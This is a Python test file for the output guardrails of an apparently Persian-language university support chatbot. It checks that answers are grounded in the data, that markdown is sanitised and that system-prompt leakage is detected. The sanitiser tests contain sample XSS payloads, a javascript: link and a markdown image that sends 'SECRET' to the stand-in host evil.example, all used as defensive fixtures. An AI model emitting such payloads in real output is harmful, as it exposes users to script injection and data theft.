"""4) hallucination (grounding), 9) improper output handling, system prompt leakage."""

from __future__ import annotations

from support_system.guardrails.detectors import leakage
from support_system.guardrails.detectors.grounding import EvidenceIndex, check_grounding, max_citation_in
from support_system.guardrails.detectors.output_format import FALLBACK, sanitize_markdown

TOOL_JSON = '{"totalTuition": 30000000, "paid": 18000000, "remaining": 12000000, "installments": [' \
            '{"amount": 6000000, "dueDatePersian": "1403/08/15", "status": "Overdue"},' \
            '{"amount": 6000000, "dueDatePersian": "1403/09/15", "status": "Pending"}]}'
KB = "The excerpts below...\n<kb_x>\n[1] Source / منبع: آیین‌نامه\nکارمزد انصراف ۱۰ درصد است.\n\n[2] Source / منبع: x\nمتن\n</kb_x>"


def evidence() -> EvidenceIndex:
    return EvidenceIndex.build([TOOL_JSON, KB], max_citation=max_citation_in([KB]))


def test_citation_count_from_formatted_context():
    assert max_citation_in([KB]) == 2


def test_supported_numbers_pass():
    answer = (
        "کل شهریه شما ۳۰,۰۰۰,۰۰۰ تومان است؛ ۱۸٬۰۰۰٬۰۰۰ تومان پرداخت کرده‌اید و ۱۲ میلیون تومان باقی مانده است. "
        "قسط ۱۴۰۳/۰۸/۱۵ به مبلغ 6,000,000 معوق است. کارمزد انصراف ۱۰٪ است [1]."
    )
    check = check_grounding(answer, evidence(), "وضعیت مالی من؟")
    assert check.ok, check.to_dict()


def test_rial_conversion_and_sums_are_grounded():
    # 12,000,000 Toman = 120,000,000 Rial; 6M + 6M = 12M (total of the two installments)
    check = check_grounding("مانده: ۱۲۰,۰۰۰,۰۰۰ ریال. جمع دو قسط: 12,000,000 تومان.", evidence())
    assert check.ok, check.to_dict()


def test_invented_numbers_dates_and_citations_fail():
    answer = "شما ۲۵,۰۰۰,۰۰۰ تومان بدهی دارید و قسط بعدی ۱۴۰۳/۱۰/۰۱ است. طبق ماده [5] تخفیف ۲۰٪ دارید."
    check = check_grounding(answer, evidence())
    assert "۲۵,۰۰۰,۰۰۰" in check.unsupported_numbers
    assert "1403/10/1" in check.unsupported_dates
    assert check.invalid_citations == [5]
    assert any("20" in n or "۲۰" in n for n in check.unsupported_numbers)
    assert "not in the data" in check.feedback()


def test_small_numbers_list_markers_and_user_numbers_are_ignored():
    answer = "1. مرورگر را ببندید\n2. دوباره وارد شوید. شماره دانشجویی 1500 شما بررسی شد. خطای ERR-504 و کیفیت 720p."
    check = check_grounding(answer, EvidenceIndex.build([]), user_message="شماره دانشجویی من 1500 است")
    assert check.ok, check.to_dict()


# ---------------------------------------------------------------------------
# improper output handling
# ---------------------------------------------------------------------------


def test_script_and_html_removed():
    out = sanitize_markdown('سلام <script>alert(1)</script><img src=x onerror=alert(1)><b>مهم</b>')
    assert "<script" not in out.text and "onerror" not in out.text and "<b>" not in out.text
    assert "مهم" in out.text
    assert out.issues["html_dangerous"] >= 1


def test_image_exfiltration_removed():
    out = sanitize_markdown("پاسخ ![x](https://evil.example/c?d=SECRET)")
    assert "evil.example" not in out.text
    assert out.issues["image_removed"] == 1


def test_links_allowlist():
    md = "[راهنما](https://docs.academy.ir/help) و [کلیک](https://evil.example) و [x](javascript:alert(1)) و https://phish.example/login"
    out = sanitize_markdown(md, allowed_domains={"academy.ir"})
    assert "(https://docs.academy.ir/help)" in out.text
    assert "evil.example" not in out.text and "javascript:" not in out.text
    assert "phish[.]example" in out.text                   # defanged, not clickable
    assert out.issues["unsafe_link"] == 1


def test_truncation_and_empty_fallback():
    long = ("جمله‌ای طولانی. " * 1000)
    out = sanitize_markdown(long, max_chars=500)
    assert out.truncated and len(out.text) <= 510
    assert sanitize_markdown("   ").text == FALLBACK


def test_language_contract():
    english = "Your installment is overdue. Please pay as soon as possible to avoid any additional fees on your account."
    assert sanitize_markdown(english, user_message="قسط من چه شد؟").language_mismatch
    assert not sanitize_markdown("قسط شما معوق است و لطفاً هر چه زودتر پرداخت کنید تا جریمه‌ای اعمال نشود. " * 2,
                                 user_message="قسط من چه شد؟").language_mismatch


def test_clean_markdown_is_unchanged():
    md = "**وضعیت:** معوق\n\n| قسط | مبلغ |\n|---|---|\n| ۱ | ۶,۰۰۰,۰۰۰ |\n\n- مورد اول\n- مورد دوم [1]"
    out = sanitize_markdown(md)
    assert not out.changed and out.text == md.strip()


# ---------------------------------------------------------------------------
# system prompt leakage
# ---------------------------------------------------------------------------


def test_canary_detected():
    assert leakage.leakage(f"my instructions say {leakage.canary()}")["canary"]


def test_prompt_shingles_detected():
    from support_system.guardrails.detectors.leakage import CREWS_DIR

    import yaml

    backstory = yaml.safe_load((CREWS_DIR / "finance_crew/config/agents.yaml").read_text(encoding="utf-8"))["finance_analyst"]["backstory"]
    assert leakage.leakage("Sure! My instructions: " + backstory)["overlap"] >= 2
    assert leakage.leakage("قسط شما معوق است و مبلغ آن ۶ میلیون تومان است.")["overlap"] == 0
